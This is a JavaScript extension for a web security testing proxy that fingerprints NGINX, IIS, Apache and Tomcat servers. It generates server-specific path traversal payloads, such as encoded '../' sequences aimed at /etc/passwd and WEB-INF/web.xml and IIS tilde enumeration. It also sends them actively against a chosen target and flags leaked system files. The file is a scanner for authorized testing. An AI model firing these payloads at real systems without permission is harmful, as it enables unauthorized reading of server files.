// NGINX/IIS Traversal — Server-specific path traversal detection and active testing
// Passive: Detects server type, generates traversal candidates.
// Active: Sends server-specific traversal payloads, compares responses.

registerExtenderCallbacks({
    extensionName: "NGINX/IIS Traversal",
    extensionDescription: "Detects server-specific path traversal patterns and actively tests NGINX alias, IIS tilde, Tomcat path params",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

var seenPaths = {};

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function getHost(url) {
    var match = /^https?:\/\/([^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function getPath(url) {
    var match = /^https?:\/\/[^\/]+(\/[^?#]*)/i.exec(url);
    return match ? match[1] : "/";
}

function getBaseUrl(url) {
    var match = /^(https?:\/\/[^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function detectServerType(resp) {
    if (!resp || !resp.headers) return "unknown";
    var server = getHeader(resp.headers, "Server") || "";
    server = server.toLowerCase();
    if (server.indexOf("nginx") !== -1) return "nginx";
    if (server.indexOf("iis") !== -1 || server.indexOf("microsoft") !== -1) return "iis";
    if (server.indexOf("apache") !== -1) return "apache";
    if (server.indexOf("tomcat") !== -1) return "tomcat";

    if (getHeader(resp.headers, "X-Powered-By")) {
        var xpb = getHeader(resp.headers, "X-Powered-By").toLowerCase();
        if (xpb.indexOf("asp.net") !== -1) return "iis";
    }

    return "unknown";
}

function detectServerFromHeaders(headers) {
    if (!headers) return "unknown";
    var server = getHeader(headers, "Server") || "";
    server = server.toLowerCase();
    if (server.indexOf("nginx") !== -1) return "nginx";
    if (server.indexOf("iis") !== -1 || server.indexOf("microsoft") !== -1) return "iis";
    if (server.indexOf("apache") !== -1) return "apache";
    if (server.indexOf("tomcat") !== -1) return "tomcat";
    return "unknown";
}

function getTraversalPayloads(serverType, path) {
    var payloads = [];
    var dirPath = path.substring(0, path.lastIndexOf("/") + 1);
    if (!dirPath) dirPath = "/";

    if (serverType === "nginx" || serverType === "unknown") {
        payloads.push({ name: "NGINX alias traversal (../)", path: dirPath + "../" });
        payloads.push({ name: "NGINX alias traversal (..%2f)", path: dirPath + "..%2f" });
        payloads.push({ name: "NGINX merge_slashes bypass", path: dirPath + "..//etc/passwd" });
        payloads.push({ name: "NGINX off-by-slash", path: dirPath.replace(/\/$/, "") + "../" });
    }

    if (serverType === "iis" || serverType === "unknown") {
        payloads.push({ name: "IIS backslash traversal", path: dirPath + "..\\" });
        payloads.push({ name: "IIS encoded backslash", path: dirPath + "..%5c" });
        payloads.push({ name: "IIS tilde enum", path: dirPath + "~1" });
        payloads.push({ name: "IIS short name wildcard", path: dirPath + "*~1*" });
        payloads.push({ name: "IIS double-dot semicolon", path: dirPath + "..;/" });
        payloads.push({ name: "IIS UNC path", path: dirPath + "..%255c..%255c" });
    }

    if (serverType === "apache" || serverType === "unknown") {
        payloads.push({ name: "Apache newline bypass", path: dirPath + "%0a" });
        payloads.push({ name: "Apache extension append", path: path.replace(/\/$/, "") + ".php/" });
        payloads.push({ name: "Apache mod_rewrite bypass", path: dirPath + "%2e%2e/%2e%2e/etc/passwd" });
    }

    if (serverType === "tomcat" || serverType === "unknown") {
        payloads.push({ name: "Tomcat ..;/ traversal", path: dirPath + "..;/" });
        payloads.push({ name: "Tomcat path param", path: dirPath + ";foo=bar/../" + path });
        payloads.push({ name: "Tomcat jsessionid", path: dirPath + ";jsessionid=test/../" });
        payloads.push({ name: "Tomcat WEB-INF", path: dirPath + "..;/WEB-INF/web.xml" });
    }

    // Universal
    payloads.push({ name: "Dot-segment bypass", path: path.replace(/\/$/, "") + "/.//" });
    payloads.push({ name: "Double URL-encoding", path: dirPath + "..%252f..%252fetc/passwd" });
    payloads.push({ name: "UTF-8 overlong", path: dirPath + "..%c0%af..%c0%afetc/passwd" });
    payloads.push({ name: "Null byte truncation", path: dirPath + "..%00/" });

    return payloads;
}

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];
        if (!resp) return [];

        var url = req.url;
        var host = getHost(url);
        var path = getPath(url);
        var baseUrl = getBaseUrl(url);
        var serverType = detectServerType(resp);

        if (/\.(css|js|png|jpg|jpeg|gif|svg|ico|woff|woff2|ttf|eot|map)$/i.test(path)) return [];
        // Without a Server header there is nothing server-specific to suggest;
        // the context-menu action still tries every technique on request.
        if (serverType === "unknown") return [];

        var pathKey = host + ":" + path;
        if (seenPaths[pathKey]) return [];
        seenPaths[pathKey] = true;

        var issues = [];
        var payloads = getTraversalPayloads(serverType, path);

        if (payloads.length > 0) {
            var candidateList = "";
            for (var c = 0; c < payloads.length; c++) {
                candidateList += "  [" + payloads[c].name + "] " + baseUrl + payloads[c].path + "\n";
            }

            var detectedServer = serverType !== "unknown" ? " (detected: " + serverType + ")" : "";

            issues.push({
                name: "Server Path Traversal Candidates" + detectedServer,
                detail: "For " + url + ", the following server-specific path traversal techniques should be tested:\n\n" + candidateList,
                severity: "info",
                confidence: "tentative",
                remediation: "Test each traversal candidate. If any returns unexpected content, the server may be vulnerable to path traversal.",
                url: url
            });

            callbacks.printOutput("[NGINX/IIS Traversal] Generated " + payloads.length + " traversal candidates for " + path + detectedServer);
        }

        // Evict cache
        var keys = Object.keys(seenPaths);
        if (keys.length > 1000) {
            var removeCount = keys.length - 800;
            for (var r = 0; r < removeCount; r++) {
                delete seenPaths[keys[r]];
            }
        }

        return issues;
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

callbacks.addContextMenuItem("Test Path Traversal", "scan");
callbacks.registerContextMenuHandler("scan", function(targetURL, requestData) {
    callbacks.printOutput("\n[NGINX/IIS Traversal] === Testing Path Traversal on " + targetURL + " ===");

    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var baseUrl = getBaseUrl(targetURL);
    var path = getPath(targetURL);

    // First, probe to detect server type
    callbacks.printOutput("[NGINX/IIS Traversal] Sending baseline request to detect server type...");
    var baseline = helpers.makeHttpRequest("GET", targetURL, headers, "");
    var serverType = "unknown";
    var baselineStatus = 0;
    var baselineLen = 0;

    if (baseline && baseline.status) {
        baselineStatus = baseline.status;
        baselineLen = baseline.body ? baseline.body.length : 0;
        serverType = detectServerFromHeaders(baseline.headers);
        callbacks.printOutput("[NGINX/IIS Traversal] Baseline: HTTP " + baselineStatus + " (" + baselineLen + " bytes), Server: " + serverType);
    }

    var payloads = getTraversalPayloads(serverType, path);
    var findings = 0;

    // Also get a known 404 baseline
    var notFoundUrl = baseUrl + "/pry-nonexistent-" + Date.now() + "/test";
    var notFoundResp = helpers.makeHttpRequest("GET", notFoundUrl, headers, "");
    var notFoundLen = (notFoundResp && notFoundResp.body) ? notFoundResp.body.length : 0;
    var notFoundStatus = notFoundResp ? notFoundResp.status : 0;

    for (var i = 0; i < payloads.length; i++) {
        var payload = payloads[i];
        var testUrl = baseUrl + payload.path;
        callbacks.printOutput("[NGINX/IIS Traversal] Testing: " + payload.name + " -> " + testUrl);

        var resp = helpers.makeHttpRequest("GET", testUrl, headers, "");
        if (!resp || !resp.status) {
            callbacks.printOutput("[NGINX/IIS Traversal]   No response");
            continue;
        }

        var respLen = resp.body ? resp.body.length : 0;
        var isDifferentFromBaseline = resp.status !== baselineStatus || Math.abs(respLen - baselineLen) > 100;
        var isDifferentFrom404 = resp.status !== notFoundStatus || Math.abs(respLen - notFoundLen) > 100;
        var hasInterestingContent = resp.body && (
            resp.body.indexOf("root:") !== -1 ||
            resp.body.indexOf("[extensions]") !== -1 ||
            resp.body.indexOf("WEB-INF") !== -1 ||
            resp.body.indexOf("<?xml") !== -1 ||
            resp.body.indexOf("Index of") !== -1 ||
            resp.body.indexOf("Directory listing") !== -1
        );

        if (hasInterestingContent) {
            callbacks.printOutput("[NGINX/IIS Traversal] FINDING: Sensitive content returned! HTTP " + resp.status + " (" + respLen + " bytes)");
            helpers.reportFinding(
                "Path Traversal: " + payload.name,
                "high",
                "The traversal payload '" + payload.name + "' at " + testUrl + " returned sensitive content " +
                "(HTTP " + resp.status + ", " + respLen + " bytes). The response contains indicators of " +
                "system files or directory listings.",
                targetURL
            );
            findings++;
        } else if (resp.status === 200 && isDifferentFromBaseline && isDifferentFrom404 && respLen > 0) {
            callbacks.printOutput("[NGINX/IIS Traversal] INTERESTING: Different response than baseline. HTTP " + resp.status + " (" + respLen + " bytes)");
            helpers.reportFinding(
                "Potential Path Traversal: " + payload.name,
                "medium",
                "The traversal payload '" + payload.name + "' at " + testUrl + " returned a different response " +
                "than the baseline (HTTP " + resp.status + ", " + respLen + " bytes vs baseline " +
                baselineStatus + ", " + baselineLen + " bytes). Manual review recommended.",
                targetURL
            );
            findings++;
        } else {
            callbacks.printOutput("[NGINX/IIS Traversal]   HTTP " + resp.status + " (" + respLen + " bytes) — no traversal indicator");
        }
    }

    if (findings === 0) {
        callbacks.printOutput("[NGINX/IIS Traversal] Result: No path traversal vulnerabilities detected.");
    } else {
        callbacks.printOutput("[NGINX/IIS Traversal] Result: " + findings + " potential traversal finding(s).");
    }
    callbacks.printOutput("[NGINX/IIS Traversal] === Path traversal test complete ===\n");
    return null;
});

callbacks.addContextMenuItem("Generate Server-Specific Payloads", "payloads");
callbacks.registerContextMenuHandler("payloads", function(targetURL, requestData) {
    callbacks.printOutput("\n[NGINX/IIS Traversal] === Generating Payloads for " + targetURL + " ===");

    var headers = (requestData && requestData.headers) ? requestData.headers : {};
    var baseUrl = getBaseUrl(targetURL);
    var path = getPath(targetURL);

    // Detect server
    var resp = helpers.makeHttpRequest("GET", targetURL, headers, "");
    var serverType = "unknown";
    if (resp && resp.headers) {
        serverType = detectServerFromHeaders(resp.headers);
    }
    callbacks.printOutput("[NGINX/IIS Traversal] Detected server: " + serverType);

    var payloads = getTraversalPayloads(serverType, path);

    callbacks.printOutput("[NGINX/IIS Traversal] Generated " + payloads.length + " payloads for " + serverType + " server:");
    for (var i = 0; i < payloads.length; i++) {
        callbacks.printOutput("  " + payloads[i].name + ": " + baseUrl + payloads[i].path);
    }
    callbacks.printOutput("[NGINX/IIS Traversal] === Payload generation complete ===\n");
    return null;
});

callbacks.printOutput("[NGINX/IIS Traversal] Extension loaded — generating server-specific path traversal candidates");
